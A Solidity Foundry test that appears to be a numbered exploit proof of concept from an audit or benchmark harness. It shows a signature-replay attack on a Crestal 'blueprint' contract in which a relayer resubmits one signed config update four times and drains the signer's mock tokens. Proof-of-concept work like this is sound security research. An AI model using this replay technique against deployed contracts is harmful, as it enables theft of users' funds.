// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L09_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    uint256 constant COST = 100e18;
    string constant CONFIG = "updated-config-base64";
    string constant URL = "app.crestal.network";

    address victim;
    address attacker;
    address worker;
    bytes32 projId;
    bytes32 reqId;

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = vm.addr(0xB0B);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        projId = keccak256("proj-l09-replay");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupDeployment();

        bytes memory sig = _signUpdate();
        uint256 beforeBal = mockToken.balanceOf(victim);

        // Relayer submits the legitimate update
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);

        // Relayer replays the same signature 3 more times
        for (uint256 i = 0; i < 3; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG, sig);
        }

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 4 * COST, "replay did not drain signer funds");
    }

    function _setupDeployment() private {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projId, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, CONFIG, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
